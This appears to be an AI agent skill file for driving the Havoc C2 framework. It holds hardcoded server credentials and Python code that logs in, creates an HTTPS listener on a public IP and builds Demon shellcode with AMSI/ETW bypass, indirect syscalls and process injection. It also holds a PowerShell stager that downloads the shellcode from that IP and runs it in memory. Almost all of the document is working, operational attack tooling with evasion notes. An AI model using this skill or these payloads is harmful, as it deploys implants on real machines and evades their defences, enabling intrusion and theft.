---
name: havoc-c2
description: "Invoke this skill to use Havoc C2 framework — a modern C2 with Demon agent, process injection, AMSI bypass, indirect syscalls, and BOF support. Alternative to Sliver for Windows-focused engagements."
---

# havoc-c2: Havoc Framework C2

Havoc C2 running at `wss://artex-havoc-1:40056` (from artex_default network).  
**Credentials:** `artex` / `artex_admin123!`

**Pre-built payload (HRVN-HTTPS listener, Ekko+jmp rax+stack dup+indirect syscall):**  
`http://171.227.118.20/demon.x64.bin` — 102,399 bytes, x64 shellcode

---

## WS API — Python client

Havoc uses a custom WebSocket JSON protocol. Auth password must be SHA3-256 hashed.

```python
import websocket, ssl, json, hashlib, base64

def sha3_256(s):
    h = hashlib.sha3_256(); h.update(s.encode()); return h.hexdigest()

ws = websocket.WebSocket(sslopt={"cert_reqs": ssl.CERT_NONE})
ws.settimeout(300)
ws.connect("wss://artex-havoc-1:40056/havoc/", timeout=10)

# Auth
ws.send(json.dumps({
    "Head": {"Event": 1, "User": "artex", "Time": "", "OneTime": ""},
    "Body": {"SubEvent": 3, "Info": {
        "User": "artex",
        "Password": sha3_256("artex_admin123!")
    }}
}))
r = json.loads(ws.recv())
# Drain startup events
for _ in range(20):
    try: ws.settimeout(1); ws.recv()
    except: break
```

---

## Add HTTPS Listener

```python
ws.send(json.dumps({
    "Head": {"Event": 2, "User": "artex", "Time": "", "OneTime": ""},
    "Body": {"SubEvent": 1, "Info": {
        "Name": "HRVN-HTTPS",
        "Protocol": "Https",
        "Hosts": "171.227.118.20",          # comma-separated string
        "HostBind": "0.0.0.0",
        "HostHeader": "",
        "HostRotation": "round-robin",
        "PortBind": "443",
        "PortConn": "443",
        "Headers": "",
        "Uris": "/update, /assets/main.js",
        "Secure": "true",                   # string not bool
        "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Proxy Enabled": "false",
        "KillDate": "0",
        "WorkingHours": "0",
    }}
}))
```

---

## Generate Demon Shellcode

```python
demon_config = {
    "Sleep": "2",
    "Jitter": "15",
    "Indirect Syscall": True,
    "Stack Duplication": True,
    "Sleep Technique": "Ekko",          # WaitForSingleObjectEx|Ekko|Zilean|Foliage
    "Sleep Jmp Gadget": "jmp rax",      # jmp rax|jmp rbx|None — REQUIRED when Sleep Technique != WaitForSingleObjectEx
    "Proxy Loading": "None",
    "Amsi/Etw Patch": "Hardware Breakpoints",  # None|Patchless|Hardware Breakpoints
    "Injection": {
        "Alloc": "Native/Syscall",      # Native/Syscall|Win32
        "Execute": "Native/Syscall",
        "Spawn64": "C:\\Windows\\System32\\notepad.exe",
        "Spawn32": "C:\\Windows\\SysWOW64\\notepad.exe",
    }
}

ws.settimeout(300)
ws.send(json.dumps({
    "Head": {"Event": 5, "User": "artex", "Time": "", "OneTime": ""},
    "Body": {"SubEvent": 2, "Info": {
        "AgentType": "Demon",
        "Listener": "HRVN-HTTPS",
        "Arch": "x64",
        "Format": "Windows Shellcode",
        "Config": json.dumps(demon_config),
    }}
}))

payload = None
while True:
    try:
        r = json.loads(ws.recv())
        event = r.get("Head", {}).get("Event", 0)
        info = r.get("Body", {}).get("Info", {})
        # Field name is PayloadArray (not Bytes)
        if event == 5 and "PayloadArray" in info:
            payload = base64.b64decode(info["PayloadArray"])
            filename = info.get("FileName", "demon.x64.bin")
            print(f"[+] {len(payload):,} bytes — {filename}")
            break
        elif event == 5:
            msg = info.get("Message", "")
            if msg: print(f"  [{info.get('MessageType','')}] {msg}", flush=True)
        elif event == 16:
            txt = info.get("Text", "")
            if txt.strip(): print(txt.strip(), flush=True)
    except websocket.WebSocketTimeoutException:
        break

ws.close()
with open("/tmp/demon.x64.bin", "wb") as f:
    f.write(payload)
```

---

## Event Types

| Event | SubEvent | Meaning |
|-------|----------|---------|
| 1 | 3 | Auth login |
| 1 | 5 | Auth response (Successful/Wrong Password) |
| 2 | 1 | Add listener |
| 4 | 4/5 | User joined/left |
| 5 | 2 | Generate payload / build progress / payload result |
| 16 | 1 | Console message (Text field) |

---

## Demon agent capabilities

| Feature | Config key |
|---------|-----------|
| Indirect syscalls | `"Indirect Syscall": True` |
| Ekko sleep | `"Sleep Technique": "Ekko"` + `"Sleep Jmp Gadget": "jmp rax"` |
| Stack spoofing | `"Stack Duplication": True` |
| AMSI/ETW bypass | `"Amsi/Etw Patch": "Hardware Breakpoints"` |
| Process injection | `"Injection": {"Alloc": "Native/Syscall", ...}` |

---

## Deliver Shellcode

```bash
# Serve via nginx (already in ARTEX)
docker cp demon.x64.bin artex-nginx-1:/usr/share/nginx/html/demon.x64.bin
# → http://171.227.118.20/demon.x64.bin

# PowerShell one-liner stager
powershell -ep bypass -c "
  $b=[System.Net.WebClient]::new().DownloadData('http://171.227.118.20/demon.x64.bin');
  $m=[System.Runtime.InteropServices.Marshal];
  $a=$m::AllocHGlobal($b.Length);
  $m::Copy($b,0,$a,$b.Length);
  \$f=[System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    \$a,[Action]);
  \$f.Invoke()
"
```

---

## Notes

- **Data race bug (Havoc 0.7)**: EventAppend() is mutex-patched in artex-havoc-1 container
- **Config JSON**: All values are strings except `Indirect Syscall`, `Stack Duplication` (bool) and `Injection` (map) — wrong type causes silent build failure or panic
- **Sleep Jmp Gadget**: REQUIRED field when Sleep Technique != WaitForSingleObjectEx; use `"jmp rax"`, `"jmp rbx"`, or `"None"` (string)
- **AMSI/ETW**: `"Hardware Breakpoints"` = patchless bypass via HW breakpoints, avoids memory patching detection
